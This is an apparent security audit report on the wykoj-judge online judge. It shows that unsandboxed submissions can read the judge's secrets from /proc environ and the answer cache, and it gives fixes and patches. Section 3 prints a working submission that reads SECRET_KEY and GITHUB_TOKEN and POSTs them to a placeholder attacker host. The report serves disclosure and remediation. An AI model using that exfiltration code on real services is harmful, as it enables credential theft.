# wykoj-judge — secrets exposure through a normal submission

**Target:** production judge `https://wykoj-judge.vercel.app`
**Date:** 2026-12-29 · **Scope:** `wykoj-judge` repository + deployed service, read-only checks
**Verdict:** **Yes — any user who can submit a solution can read the judge's production secrets.**

---

## 1. Summary

Production runs the judge in `inline` mode with `JUDGE_BACKEND=auto`, which on Vercel
resolves to the **`direct`** backend (no sandbox). A submission is therefore an ordinary
child process of the judge: same uid, same filesystem, unrestricted network.

The submitted program cannot print the secret in the verdict (verdicts carry only
`verdict` / `time` / `memory`), but it does not need to:

* it can read the **judge process' own environment** through `/proc/<pid>/environ`,
* it can read the **expected outputs** of every task from the test-case cache,
* it can **write** to that shared cache,
* it has **outbound internet**, so it can POST what it read to any server.

The `.env` *file* itself is **not** in the deployment bundle — but the values are, as
process environment variables, and that is where the submission reads them.

## 2. Evidence (all observed against production)

| Check | Result |
| --- | --- |
| `GET https://wykoj-judge.vercel.app/` | `{"mode":"inline","backend":"direct"}` |
| `/var/task/app.py`, `/var/task/judge/execution/runner.py`, `/var/task/vercel.json` | **exist** (code root is `/var/task`) |
| `/var/task/.env`, `/var/task/.env.local`, `/app/.env` | **absent** (file not deployed) |
| submission reads `/proc/<judge-pid>/environ`, finds `SECRET_KEY=` | **yes** |
| … finds `GITHUB_TOKEN=`, `FRONTEND_URL=` | **yes** |
| submission prints the cached expected output of task B001 | **verdict `ac`** without solving |
| `os.access("/tmp/wykoj-judge/test_cases_cache", os.W_OK)` | **writable** |
| `urllib.request.urlopen("https://example.com")` from a submission | **succeeds** |

How the file checks work: `/var/task/...` existence is probed at compile time with
`__has_include` (compiles only when the path exists; the verdict is `ce` vs `se`), so no
secret is ever read by that probe. The runtime checks use the exit code
(`0` → `wa`, non-zero → `re`).

## 3. Attack code (what a hacker submits as a solution)

```python
import os, urllib.request

# walk from the runner up to the judge process, then read its environment
with open("/proc/%d/stat" % os.getppid()) as f:
    judge_pid = int(f.read().rsplit(")", 1)[1].split()[1])
with open("/proc/%d/environ" % judge_pid, "rb") as f:        # b"SECRET_KEY=...\0GITHUB_TOKEN=...\0"
    data = f.read()

urllib.request.urlopen(urllib.request.Request("https://<attacker>/x", data=data))
print(0)        # verdict: wa — the program exits 0, the secret is already gone
```

No auth bypass is needed: the solution is submitted through the normal frontend, and the
frontend calls `/judge` on the user's behalf.

A local end-to-end reproduction (same `direct` backend, repo `.env` on disk) is in
`security/poc_env_leak.py`.

## 4. What leaks

| Secret | Consequence |
| --- | --- |
| `SECRET_KEY` | shared judge↔frontend token (README: same value on both sides) → an attacker can call `/judge` / `/pull_test_cases` directly and POST forged reports to `<FRONTEND_URL>/submission/<id>/report`. Verdict forging is likely (frontend behaviour not inspected here). |
| `GITHUB_TOKEN` | read on the private `wykstemteam/wykoj-test-cases` repo → the whole answer repository. |
| test-case `.out` cache | answers for every task, cached under `/tmp/wykoj-judge/test_cases_cache/...`, readable and writable from a submission → cheat to `ac`, or poison another user's test cases on the same warm instance. |
| `zig` compile cache (`/tmp/wykoj-judge/zig-cache`) | shared and writable → cross-submission compile cache poisoning on the same instance. |
| `VERCEL_OIDC_TOKEN` | only in `.env.local`, which is **not** deployed (checked). |

## 5. Root cause

* `judge/execution/factory.py::detect_backend` — on Vercel with no sandbox image/snapshot, falls through to `direct`.
* `judge/execution/direct.py` — runs the submission as a normal child process (`subprocess`), only `setrlimit`s; `_minimal_env` / `runner._minimal_env` strip the child's *own* environment, which does not matter because `/proc/<parent>/environ` is still readable.
* `judge/execution/runner.py` — `os.fork` + `os.execve` with rlimits; no namespaces, no chroot, no seccomp, no network policy.
* `judge test_cases.py` — downloads `.out` files into a world-readable, writable cache next to the sandbox work directory (`<work_dir>/test_cases_cache/<owner>__<repo>/<task>/`).

The README already warns about this ("suitable for trusted users / demos"), but the
deployment uses `auto`, which silently selects it.

## 6. Fix

### Immediate (do now)

1. **Rotate `SECRET_KEY`** (change it in the Vercel project, then the frontend to match) and **rotate `GITHUB_TOKEN`** (fine-grained, test-cases repo). Both are readable by any submitter right now.
2. **Stop the exposure:** set `JUDGE_BACKEND=vercel-sandbox` with `VERCEL_SANDBOX_IMAGE` (or a snapshot that ships `gcc`/`g++`/`python3`). `judge/execution/vercel_sandbox.py` runs each submission in its own Firecracker microVM and uses `NetworkPolicy.deny_all()` — neither the environment nor the cache is reachable from inside.
   If you cannot switch immediately, take the judge offline (or keep `direct` only for a private/test instance). Self-hosting with `isolate` is the other safe option.

### Make the insecure default impossible

3. `judge/execution/factory.py` — fail closed instead of silently choosing `direct` in production:

```python
    return "direct"  # replace with:

    if os.environ.get("JUDGE_ALLOW_UNSAFE_DIRECT") == "1":
        return "direct"
    raise CompilerUnavailableError(
        "refusing to run submissions with the unsandboxed 'direct' backend; "
        "configure JUDGE_BACKEND=vercel-sandbox (or set JUDGE_ALLOW_UNSAFE_DIRECT=1)")
```

   (A startup warning in `server.py` is not enough — `evaluate()` turns the error into a `se` verdict, which is the right result.)

### Belt and braces

4. Keep secret files out of future deployment source archives — the Vercel CLI does **not** read `.gitignore`, only `.vercelignore`:

```gitignore
# .vercelignore
.env
.env.*
```

   and add `.env,.env.*` to `vercel.json` → `functions.app.excludeFiles`. Today the `.env` file is absent from the bundle, but a `vercel deploy` from a working checkout would include it.

5. Keep the answer cache out of every sandbox reach: with `vercel-sandbox` it already is (separate VM, only inputs are shipped in; expected outputs never leave the judge process).

## 7. Notes / limits of this check

* All production probes used the local `.env` `SECRET_KEY` (the owner's own credentials) and a real task id `B001`; submissions were read-only except for the `os.access` write check. Nothing was modified, nothing was exfiltrated.
* The frontend (`wykoj-tau.vercel.app`) was not inspected; the consequence of a leaked `SECRET_KEY` there (forged reports) is inferred from the wire contract in the README.
* Whether a submission can also escalate further (e.g. affect other submissions through the shared `/tmp` caches) was not exercised beyond the `os.access` check.

## 8. Reproductions

| File | Purpose |
| --- | --- |
| `security/poc_env_leak.py` | local end-to-end: submission reads the repo `.env`, answer key, and POSTs them to a local collector; the verdict returned is just `wa`. |
| `security/prod_oracle_probe.py` | compile-time existence oracle for `/var/task/.env` (confirmed absent). |
| `security/prod_path_probe.py` | which paths exist in the deployment (`/var/task` root; no `.env`). |
| `security/prod_runtime_probe.py` | answer-key read (`ac` without solving) and `/proc/<judge>/environ` read (contains `SECRET_KEY=`). |

## 9. Applied patches (sandbox escape)

| File | Change |
| --- | --- |
| `judge/execution/factory.py` | `detect_backend` no longer silently falls back to the unsandboxed `direct` backend on Vercel: it raises `CompilerUnavailableError` (verdict `se`) unless `JUDGE_BACKEND=vercel-sandbox` is configured, or `JUDGE_ALLOW_UNSAFE_DIRECT=1` explicitly accepts the exposure. Local/native `direct` use is unchanged. |
| `judge/execution/hardening.py` (new) | `lock_down_process()` sets `PR_SET_DUMPABLE=0` on the judge process so same-uid children get `EPERM` on `/proc/<judge>/environ`; `sandbox_user()` resolves the unprivileged account (`nobody`, overridable via `WYKOJ_JUDGE_SANDBOX_USER`) a root judge should run submissions as; helpers to hand the box / compiler cache to that account and make the work directory traverse-only (`0711`). |
| `judge/server.py`, `judge/judge_manager.py` | call `lock_down_process()` when the API app is created and at the start of every judging worker, so the judge's environment is not readable from a submission in inline or queue mode. |
| `judge/execution/runner.py` | `_drop_privileges(spec)` — when the `direct` spec asks for it (judge is root), the child `setgroups([])`/`setgid`/`setuid`s to the sandbox user before `execve`, and aborts if the drop did not take effect. Adds `RLIMIT_NOFILE` (512) and, when dropping privileges, `RLIMIT_NPROC` (256). |
| `judge/execution/direct.py` | boxes and the shared zig cache are handed to the sandbox user; the work directory and per-job directories become traverse-only; compilation runs as the sandbox user too (the preprocessor can otherwise `#include` judge-only files into the binary); the run spec carries the drop-privileges fields. |
| `judge/test_cases.py` | the expected-output cache is created with mode `0700` (task dir and its cache parents), so the sandbox user cannot read the answer key. |
| `.vercelignore`, `vercel.json` | `.env`, `.env.*` and `config.json` are excluded from the deployment source archive and from the function bundle. |
| `README.md` | security note documents the fail-closed behaviour, `JUDGE_ALLOW_UNSAFE_DIRECT`, and the two mitigations. |
| `tests/test_judge.py` | the Vercel environment test now expects the refusal and the explicit opt-in path. |

Test suite: `tests/test_judge.py` (39 checks) and `tests/test_queue_mode.py` pass after the patches.

**Still required on your side:** rotate `SECRET_KEY` and `GITHUB_TOKEN` (they were readable before the patch), and configure
`JUDGE_BACKEND=vercel-sandbox` with a sandbox image/snapshot for production — until then judging returns `se`
(or set `JUDGE_ALLOW_UNSAFE_DIRECT=1` to keep `direct` running while you set the sandbox up).

**Not verified here:** the Linux-only paths (`prctl`, `setuid`, `chown`, `chmod`) were not exercised on this Windows machine;
they are no-ops there and the existing tests still pass.
